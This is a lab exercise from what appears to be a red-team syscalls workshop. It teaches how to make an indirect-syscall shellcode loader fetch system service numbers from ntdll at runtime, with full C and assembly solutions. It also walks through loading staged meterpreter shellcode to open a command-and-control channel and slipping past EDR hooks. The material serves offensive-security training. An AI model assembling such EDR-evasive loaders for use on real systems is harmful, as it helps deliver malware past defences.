## LAB Exercise: Dynamically Retrieving SSNs via APIs

In the first bonus chapter we want to improve our indirect syscall loader. Until now, we had the limitation that our loader would only work in the context of the Windows version that was used to debug the system service numbers (SSNs) for the used native functions ``NtAllocateVirtualMemory``, ``NtWriteVirtualMemory``, ``NtCreateThreadEx`` and ``NtWaitForSingleObject``. Why? Because to get the basics for direct and indirect syscalls, we have implemented the SSNs as hardcoded values in our assembly resource file. But normally, when we are preparing for a red team engagement, we do not know the Windows version of our target client. So we want to make our indirect syscall loader a bit more flexible and instead of hardcoding the SSNs, we want to retrieve them dynamically at runtime from ntdll.dll. 

In this tutorial the dynamic retrieval of SSNs is done using the Windows APIs `GetModuleHandleA` and `GetProcAddress`. We have already used both APIs for the first time in the indirect syscall loader with hardcoded SSNs to dynamically retrieve the address from the syscall instruction in the syscall stub from a function. In this case, we will use it to additionally dynamically retrieve the SSN for each native function we use in the code.

### Prerequisite 
- Chapter 7 has been completed and you already have a working indirect syscall poc that currently uses hardcoded SSNs.
  

## Exercise Tasks: 
### Improve your indirect syscall loader to dynamically retrieve SSNs.
| Task Nr.   | Task Description |
| :---:      | ---              |
|  1         | To implement the dynamic SSN retrieval functionality, you will need to complete the following tasks: <ul><li>Complete the missing code in the ``main`` code section</li><li>Complete the missing code in the ``syscalls.asm`` file</li></ul>                  |
| 2          | Create a staged x64 meterpreter shellcode with msfvenom, copy it to the poc and compile the poc.                |
| 3          | Create and run a staged x64 meterpreter listener using msfconsole.                 |
| 4          | Run your compiled .exe and check that a stable command and control channel opens.                 |

### Analyse the Loader
| Task Nr.   | Task Description |
| :---:      | ---              |
| 5          | Use **x64dbg** to debug or analyse the loader. <ul><li>What differences can you see between a loader with hardcoded SSNs and a loader that dynamically retrieves SSNs at runtime?</li></ul>                |

## Visual Studio
As mentioned, you will need an already working indirect syscall loader poc by the end of chapter 7. Based on this, we want to improve our indirect syscall loader to retrieve the SSNs dynamically at runtime, rather than hardcoding them.  
  
### Start Address Native Function
In order to be able to dynamically retrieve the SSN for each of the native functions used in our code, we first need to define a pointer to a function that holds the start address of that function. If you remember, this part of the code was already implemented in the chapter where we built the indirect syscall loader, because we used the same principle to get the address for the syscall instruction of each function. That part of the code in the main code is already implemented.  
<details>
<summary>Code</summary>
    
```C
// Declare and initialize a pointer to the NtAllocateVirtualMemory function and get the address of the NtAllocateVirtualMemory function in the ntdll.dll module
    UINT_PTR pNtAllocateVirtualMemory = (UINT_PTR)GetProcAddress(hNtdll, "NtAllocateVirtualMemory");
    UINT_PTR pNtWriteVirtualMemory = (UINT_PTR)GetProcAddress(hNtdll, "NtWriteVirtualMemory");
    UINT_PTR pNtCreateThreadEx = (UINT_PTR)GetProcAddress(hNtdll, "NtCreateThreadEx");
    UINT_PTR pNtWaitForSingleObject = (UINT_PTR)GetProcAddress(hNtdll, "NtWaitForSingleObject");     
```
     
</details>

### GetProcAddress - System Service Number (SSN)
In the next step, we want to get the effective memory address from the ``SSN`` in the ``syscall stub`` of the native function by adding the necessary offset to the start address of the native function that we retrieved in the previous step. To get the memory address from the syscall instruction, we need to add ``4-bytes``. Why ``4-bytes``? Because this is the offset calculated from the start address of the native function.

<details>

![01](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/9a4c021f-e5ef-4861-93f7-ee8275902057)

</details>   

#### `Task` 
This code is shows the concept in context for the native function ``NtAllocateVirtualMemory`` and must be completed by the workshop attendee for the other three native functions ``NtWriteVirtualMemory``, ``NtCreateThreadEx`` and ``NtWaitForSingleObject``.
<details>
<summary>Code</summary>
    
```C
// Here we're retrieving the system call number for each function. The syscall number is used to identify the syscall when the program uses the syscall instruction.
    // It's assumed that the syscall number is located 4 bytes into the function.
    wNtAllocateVirtualMemory = ((unsigned char*)(pNtAllocateVirtualMemory + 4))[0];     
```
     
</details>   

If it was not possible for you to complete this code section, don`t worry it will work next time and additionally you can find the complete code in the following solution section. 

<details>
<summary>Solution</summary>
    
```C
// Here we're retrieving the system call number for each function. The syscall number is used to identify the syscall when the program uses the syscall instruction.
    // It's assumed that the syscall number is located 4 bytes into the function.
    wNtAllocateVirtualMemory = ((unsigned char*)(pNtAllocateVirtualMemory + 4))[0];
    wNtWriteVirtualMemory = ((unsigned char*)(pNtWriteVirtualMemory + 4))[0];
    wNtCreateThreadEx = ((unsigned char*)(pNtCreateThreadEx + 4))[0];
    wNtWaitForSingleObject = ((unsigned char*)(pNtWaitForSingleObject + 4))[0];    
```
     
</details>

### Global Variables
To store the memory address from the SSN of the respective native function, and also to be able to provide the memory address later for the assembly code in the ``syscalls.asm`` file, we declare a global variable for each SSN address, which is declared as a DWORD. 

#### `Task`
Again, based on the following code, which shows the concept in the context of the native function ``NtAllocateVirtualMemory``, the workshop attendee will need to complete the code for the other native functions ``NtWriteVirtualMemory``, ``NtCreateThreadEx`` and ``NtWaitForSingleObject``.

<details>
<summary>Code</summary>
    
```C
// Global DWORD (double words) that will hold the SSN
DWORD wNtAllocateVirtualMemory;       
```
     
</details>   

If it was not possible for you to complete this code section, don`t worry it will work next time and additionally you can find the complete code in the following solution section. 

<details>
<summary>Solution</summary>
    
```C
// Declare global variables to hold the syscall instruction addresses
DWORD wNtAllocateVirtualMemory;
DWORD wNtWriteVirtualMemory;
DWORD wNtCreateThreadEx;
DWORD wNtWaitForSingleObject;     
```
     
</details>



### Assembly Instructions
Again, we don't want to ask ntdll for the syscall stub, we want to replace the hardcoded SSN with the variable that holds the SSN for the respective native function. Again, based on the following code, which shows the concept in the context of the native function ``NtAllocateVirtualMemory``, the workshop attendee will need to complete the code for the other native functions ``NtWriteVirtualMemory``, ``NtCreateThreadEx`` and ``NtWaitForSingleObject``.  
  
<details>
<summary>Code</summary>

```asm
  EXTERN wNtAllocateVirtualMemory:DWORD               ; Holds the dynamic retrieved SSN for NtAllocateVirtualMemory 
  EXTERN sysAddrNtAllocateVirtualMemory:QWORD         ; Holds the actual address of the NtAllocateVirtualMemory syscall in ntdll.dll.
     
.CODE  ; Start the code section

; Procedure for the NtAllocateVirtualMemory syscall
NtAllocateVirtualMemory PROC
    mov r10, rcx                                    ; Move the contents of rcx to r10. This is necessary because the syscall instruction in 64-bit Windows expects the parameters to be in the r10 and rdx registers.
    mov eax, wNtAllocateVirtualMemory               ; Move the syscall number into the eax register.
    jmp QWORD PTR [sysAddrNtAllocateVirtualMemory]  ; Jump to the actual syscall.
NtAllocateVirtualMemory ENDP                     	; End of the procedure.     
     
END  ; End of the module     
     
```
 
</details>

#### `Task`  
It is **your task** to **add** the ``syscalls.asm`` file as a resource (existing item) to the indirect syscall loader project and **complete the assembler code and C code** for the other three missing native APIs ``NtWriteVirtualMemory``, ``NtCreateThreadEx`` and ``NtWaitForSingleObject``.

If you are unable to complete the assembly code at this time, you can use the assembly code from the solution and paste it into the ``syscalls.asm`` file in the **direct syscall loader poc**. 
    
<details>
    <summary>Solution</summary>

```asm
  
EXTERN wNtAllocateVirtualMemory:DWORD               ; Holds the dynamic retrieved SSN for NtAllocateVirtualMemory
EXTERN wNtWriteVirtualMemory:DWORD                  ; Holds the dynamic retrieved SSN for NtWriteVirtualMemory
EXTERN wNtCreateThreadEx:DWORD                      ; Holds the dynamic retrieved SSN for NtCreateThreadEx
EXTERN wNtWaitForSingleObject:DWORD                 ; Holds the dynamic retrieved SSN for NtWaitForSingleObject

EXTERN sysAddrNtAllocateVirtualMemory:QWORD         ; The actual address of the NtAllocateVirtualMemory syscall in ntdll.dll.
EXTERN sysAddrNtWriteVirtualMemory:QWORD            ; The actual address of the NtWriteVirtualMemory syscall in ntdll.dll.
EXTERN sysAddrNtCreateThreadEx:QWORD                ; The actual address of the NtCreateThreadEx syscall in ntdll.dll.
EXTERN sysAddrNtWaitForSingleObject:QWORD           ; The actual address of the NtWaitForSingleObject syscall in ntdll.dll.


.CODE  ; Start the code section

; Procedure for the NtAllocateVirtualMemory syscall
NtAllocateVirtualMemory PROC
    mov r10, rcx                                    ; Move the contents of rcx to r10. This is necessary because the syscall instruction in 64-bit Windows expects the parameters to be in the r10 and rdx registers.
    mov eax, wNtAllocateVirtualMemory               ; Move the syscall number into the eax register.
    jmp QWORD PTR [sysAddrNtAllocateVirtualMemory]  ; Jump to the actual syscall.
NtAllocateVirtualMemory ENDP                     	  ; End of the procedure.


; Similar procedures for NtWriteVirtualMemory syscalls
NtWriteVirtualMemory PROC
    mov r10, rcx
    mov eax, wNtWriteVirtualMemory
    jmp QWORD PTR [sysAddrNtWriteVirtualMemory]
NtWriteVirtualMemory ENDP


; Similar procedures for NtCreateThreadEx syscalls
NtCreateThreadEx PROC
    mov r10, rcx
    mov eax, wNtCreateThreadEx
    jmp QWORD PTR [sysAddrNtCreateThreadEx]
NtCreateThreadEx ENDP


; Similar procedures for NtWaitForSingleObject syscalls
NtWaitForSingleObject PROC
    mov r10, rcx
    mov eax, wNtWaitForSingleObject
    jmp QWORD PTR [sysAddrNtWaitForSingleObject]
NtWaitForSingleObject ENDP

END  ; End of the module
```
    
</details>


  

## Loader Analysis: x64dbg 
The first step is to run your direct syscall loader, check that the .exe is running and that a stable meterpreter C2 channel is open. 
Then we open x64dbg and attach to the running process, note that if you open the indirect syscall loader directly in x64dbg, you need to run the assembly first.
     
<details>
<p align="center">
<img width="800" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/91fdb608-8ae0-4f8a-add7-0b848f0790b2">
</p>
<p align="center">
<img width="800" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/62d42492-73ca-4124-91a1-2cc64567cce3">
</p>
</details>

#### `Task`  
Now we want to analyse the loader with x64dbg. We also want to compare the results with the loader that uses hardcoded SSNs. What results do you expect?
<details>
<summary>Results</summary>

First, by comparing the global variables, we can observe the additional declared variables used to hold the dynamically retrieved SSNs.

![04](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/999a536e-91e8-4f3f-9556-c3dbcf3dd622)

![05](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/29b73700-6bec-4c40-8592-43c0a37e9a59)


We can also see that the SSNs are no longer hardcoded, instead the SSNs are dynamically retrieved by getting the start address of the function using ``GetProcAddress`` and adding the necessary offset of ``4-bytes``. We also see the global variables starting with ``w*``, which hold the dynamically retrieved SSNs.

![06](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/17bf5bce-eabb-42c1-937a-5c987a3c7d1e)

![07](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/2da627cb-5ed5-4835-b44d-55bedb71de09)

![08](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/6e8e8a33-7326-4a8c-95bb-4af2e4c3a5ff)

</details>


  ## Summary:
- Made the transition from hardcoded SSNs to dynamically retrieved SSNs via ``GetProcAddress``.
- Dynamically retrieved SSNs are stored in globally declared variables. 
- Dynamically retrieved SSNs give us more flexibility in terms of targeting different versions of Windows.

## Limitations
- Depending on the EDR, this approach may or may not work if the ``GetModuleHandleA`` and ``GetProcAddress`` functions are hooked. This leads to a bit of a chicken/egg problem, because we use direct or indirect syscalls to get rid of the hooks, but the functions needed to get the SSNs dynamically are themselves hooked. We will look at this in the next chapter.